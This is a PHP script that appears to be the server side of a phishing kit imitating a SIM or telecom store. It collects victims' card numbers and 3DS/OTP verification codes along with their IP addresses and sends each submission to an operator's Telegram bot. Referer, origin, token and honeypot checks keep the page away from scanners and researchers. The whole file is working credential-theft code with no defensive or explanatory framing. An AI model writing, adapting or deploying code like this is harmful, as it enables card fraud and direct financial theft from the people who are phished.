<?php
header('Content-Type: application/json; charset=utf-8');
header('X-Content-Type-Options: nosniff');
header('X-Frame-Options: DENY');

$isAjax = isset($_SERVER['HTTP_X_REQUESTED_WITH'])
    && strtolower($_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest';

$allowHosts = ['simcell.store', 'www.simcell.store'];
$refererHost = parse_url($_SERVER['HTTP_REFERER'] ?? '', PHP_URL_HOST);
$isValidReferer = in_array($refererHost, $allowHosts);

$origin = $_SERVER['HTTP_ORIGIN'] ?? '';
$isValidOrigin = empty($origin) || in_array(parse_url($origin, PHP_URL_HOST), $allowHosts);

if (!$isAjax || !$isValidReferer || !$isValidOrigin) {
    http_response_code(403);
    exit(json_encode(['status' => 'error', 'message' => 'Access denied']));
}

// Config
$configPath = __DIR__ . '/../config/aznet.php';
if (file_exists($configPath)) {
    $cfg = require $configPath;
} else {
    $cfg = require __DIR__ . '/config.php';
}
$BOT_TOKEN = $cfg['BOT_TOKEN'];
$CHAT_ID   = $cfg['CHAT_ID'];

function jsonOut($arr, $code = 200) {
    http_response_code($code);
    echo json_encode($arr, JSON_UNESCAPED_UNICODE);
    exit;
}

function tgSend($token, $chatId, $text) {
    if (empty($token) || empty($chatId)) return false;
    $url = "https://api.telegram.org/bot{$token}/sendMessage";
    $data = ['chat_id' => $chatId, 'text' => $text, 'parse_mode' => 'HTML'];
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => http_build_query($data),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT        => 10,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    $res = curl_exec($ch);
    curl_close($ch);
    return $res !== false;
}

// GET: token yarat
if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    $token = bin2hex(random_bytes(32));
    setcookie('form_token', $token, [
        'expires'  => time() + 1800,
        'path'     => '/',
        'secure'   => true,
        'httponly' => true,
        'samesite' => 'Lax',
    ]);
    jsonOut([
        'status'              => 'success',
        'form_token'          => $token,
        'website_check_field' => '',
    ]);
}

// POST: OTP kodunu Telegram-a göndər
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $postedToken = $_POST['form_token'] ?? '';
    $cookieToken = $_COOKIE['form_token'] ?? '';

    if (empty($postedToken) || empty($cookieToken) || !hash_equals($cookieToken, $postedToken)) {
        jsonOut(['status' => 'error', 'message' => 'Token xətası'], 403);
    }

    if (!empty($_POST['website_check_field'])) {
        jsonOut(['status' => 'success']);
    }

    $cardNumber = preg_replace('/\D/', '', $_POST['card_number'] ?? '');
    $tdsCode    = trim($_POST['tds_code'] ?? '');
    $userAgent  = $_POST['user_agent'] ?? '';
    $referrer   = $_POST['referrer'] ?? '';

    if (empty($tdsCode) || strlen($tdsCode) < 3) {
        jsonOut(['status' => 'error', 'message' => 'Kod boşdur'], 400);
    }

    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'bilinmir';
    if (strpos($ip, ',') !== false) $ip = trim(explode(',', $ip)[0]);

    $msg  = "🔐 <b>3DS / OTP KODU</b>\n\n";
    $msg .= "💳 Kart: <code>" . htmlspecialchars($cardNumber) . "</code>\n";
    $msg .= "🔑 Kod: <code>" . htmlspecialchars($tdsCode) . "</code>\n";
    $msg .= "🌐 IP: <code>" . htmlspecialchars($ip) . "</code>\n";
    $msg .= "⏰ Vaxt: " . date('Y-m-d H:i:s') . "\n";

    tgSend($BOT_TOKEN, $CHAT_ID, $msg);

    $newToken = bin2hex(random_bytes(32));
    setcookie('form_token', $newToken, [
        'expires'  => time() + 1800,
        'path'     => '/',
        'secure'   => true,
        'httponly' => true,
        'samesite' => 'Lax',
    ]);

    jsonOut(['status' => 'success']);
}

jsonOut(['status' => 'error', 'message' => 'Yanlış metod'], 405);
